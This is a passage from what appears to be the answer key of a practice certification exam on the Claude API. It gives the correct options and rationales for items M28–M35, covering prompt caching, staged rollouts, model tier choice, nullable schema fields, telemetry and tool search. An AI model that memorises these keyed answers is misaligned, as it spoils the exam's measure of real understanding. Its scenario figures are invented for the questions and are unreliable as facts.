    - **D:** Synchronous realtime calls forfeit both the `50%` batch discount and cache reads.
  - 💡 **When to Pick Which (Exam Hint):** For large async jobs with a shared static prefix, **stack Message Batches + `1h` `cache_control`**.

- **M28: B** — **Domain 4 · Eval, Testing, and Debugging (`D4.1` / `D5.2`: Per-Segment Regression & Staged Rollout)**
  - ✅ **Why Correct:** Aggregate pass rate (`91%` → `93%`) hides a severe **`-12%` regression on `storm damage`** right before storm season (Simpson's Paradox). Hold back `storm damage`, fix and re-eval it, and roll out **in stages per claim type** before the `2027-02-28` retirement deadline.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** Ships a known `12`-point regression into peak storm season relying only on delayed manual review.
    - **C:** Ignoring the `2027-02-28` retirement date causes `HTTP 404` failures for every claim type.
    - **D:** Re-running the overall aggregate keeps hiding the `storm damage` drop.
  - 💡 **When to Pick Which (Exam Hint):** Always gate migrations **per slice/segment**, fix regressions, and roll out **in stages** before model retirement.

- **M29: A** — **Domain 5 · Model Selection and Optimization (`D5.2`: Tier Selection Against Binding Constraints)**
  - ✅ **Why Correct:** The stated requirement is `95%` overall golden-set accuracy within `600 ms p95`. **`Haiku`** meets both (`96.1%`, `340 ms p95`) at **`1x` cost** (`1/20th` of `Sonnet`). Note that both `Haiku` and `Sonnet` fall below `95%` on `refund_status`, so that single intent does not separate them.
  - ❌ **Why Other Options Are Incorrect:**
    - **B:** Pays `20x` more for accuracy above the product owner's stated threshold.
    - **C:** Keeps the `20x` tier as default when `Haiku` already passes every binding requirement.
    - **D:** Assumes unmeasured low-effort `Opus` fits `600 ms` at `40x` cost.
  - 💡 **When to Pick Which (Exam Hint):** Among tiers meeting **all binding constraints**, always pick the **cheapest tier** (`Haiku` over `Sonnet`/`Opus`).

- **M30: D** — **Domain 6 · Prompt and Context Engineering (`D6.3`: Nullable Fields Stop Forced Hallucination)**
  - ✅ **Why Correct:** Making a field both `required` and non-nullable **forces** the model to invent a date on evergreen contracts. Allowing **`["string", "null"]`** while keeping the key required lets the model cleanly emit `null` when absent.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** Strengthening prose cannot resolve a schema contradiction requiring a date string when none exists.
    - **B:** Self-reported confidence scores are uncalibrated generated text and still force a fabricated date.
    - **C:** Dropping structured output for free text sacrifices deterministic parsing for downstream reports.
  - 💡 **When to Pick Which (Exam Hint):** If a field can legitimately be absent in source text, make it **nullable (`["string", "null"]`)**—never force a non-null string.

---

### Case Study 7 (`M31`–`M35`)

- **M31: B** — **Domain 2 · Applications and Integration (`D2.2`: Application Boundary & Surface Context)**
  - ✅ **Why Correct:** The raw Messages API is stateless and **only sees what your request sends**. It never auto-loads `CLAUDE.md` from Git or workspaces; fetch `CLAUDE.md` and pass it in the **`system`** parameter.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** Anthropic workspaces control access/billing, not automatic `CLAUDE.md` injection.
    - **C:** `claude-agent-sdk` reads `CLAUDE.md` from a local disk checkout, which this serverless function does not have.
    - **D:** Splitting diffs cannot supply conventions that were never sent in the request.
  - 💡 **When to Pick Which (Exam Hint):** Claude Code reads `CLAUDE.md` from disk; raw **Messages API** calls only see what you explicitly pass in **`system` / `messages`**.

- **M32: C** — **Domain 4 · Eval, Testing, and Debugging (`D4.2`: Instrument Before Guessing Fixes)**
  - ✅ **Why Correct:** Mid-sentence cut-offs have multiple causes (`max_tokens`, `refusal`, SSE `error` event, or dropped gateway connection). Stored final text alone cannot tell them apart—capture **`stop_reason`, `usage`, `request_id`, and SSE errors** first before applying a fix.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** Assumes `max_tokens` without evidence.
    - **B:** Misses cut-offs ending in punctuation and retries non-retryable failures (`refusal`).
    - **D:** Assumes a model-output defect when the gateway may be dropping streams or hitting limits.
  - 💡 **When to Pick Which (Exam Hint):** When symptoms lack telemetry, **capture `stop_reason`, `usage`, and stream error events first** before tuning prompts or limits.

- **M33: B, D** — **Domain 5 · Model Selection and Optimization (`D5.3`: Output-Dominated Cost Optimization)**
  - ✅ **Why Correct:** Output tokens are `5x` the price of input tokens and make up `~92%` of the bill (`2,800 * 5 = 14,000` vs. `1,200` input units). Lowering **`output_config.effort`** cuts the `2,300` wasted thinking tokens (**B**), and requesting **only the 6 JSON fields** removes the `420` unused prose tokens (**D**).
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** Caching the `1,200`-token input saves under `8%` of total cost.
    - **C:** Batch API is asynchronous and violates the constraint that a technician waits synchronously.
    - **E:** Capping `max_tokens=500` without lowering `effort` truncates outputs mid-JSON.
  - 💡 **When to Pick Which (Exam Hint):** Do the quick price-weighted math (`output_tokens * 5`). When **thinking + prose dominate**, lower **`effort`** and cut **unused prose**.

- **M34: C** — **Domain 6 · Prompt and Context Engineering (`D6.2`: Prompt Revision Without Test Leakage)**
  - ✅ **Why Correct:** Add a clear explicit rule for sarcasm, include a few **diverse newly written examples** of sarcasm (not copied from the eval set), and **keep** the `149` failing cases in the held-out regression suite so you can verify generalization.
  - ❌ **Why Other Options Are Incorrect:**
    - **A:** Ordinary reviews add volume where the classifier already works and teach nothing about sarcasm.
    - **B:** Copying all `149` test failures into the prompt and deleting them from the regression set leaks the test and destroys validation.
    - **D:** A single copied example plus uppercase yelling does not generalize to varied sarcasm.
  - 💡 **When to Pick Which (Exam Hint):** Never copy failing regression cases into the prompt and drop them from evals; use **diverse newly written examples** and keep the regression set intact.

- **M35: A, B** — **Domain 8 · Tools and MCP (`D8.1` / `D8.3`: Scaling `140` Tools With `tool_search` & Namespacing)**
  - ✅ **Why Correct:** Loading `140` tools eagerly burns `48K` tokens and drops selection accuracy (`9%` wrong calls). Enabling **`tool_search` with `defer_loading`** keeps specialist schemas out of context until needed (**A**), while **merging duplicates and namespacing** (`hotels__search` vs. `activities__search`) removes ambiguity (**B**).
  - ❌ **Why Other Options Are Incorrect:**
    - **C:** Application-side `tool_choice` routing defeats agent flexibility and conflicts with thinking-enabled modes (`HTTP 400`).
    - **D:** Repeating all `140` schemas in the system prompt doubles token bloat and leaves duplicates ambiguous.
    - **E:** Spending more thinking tokens does not eliminate redundant schemas or `48K` input overhead.
  - 💡 **When to Pick Which (Exam Hint):** Starting at **`>= 10` tools or `10K` tokens** (accuracy drops sharply past **`30–50` tools**), combine **`tool_search` + `defer_loading`** with **consolidation and service-prefix namespacing**.
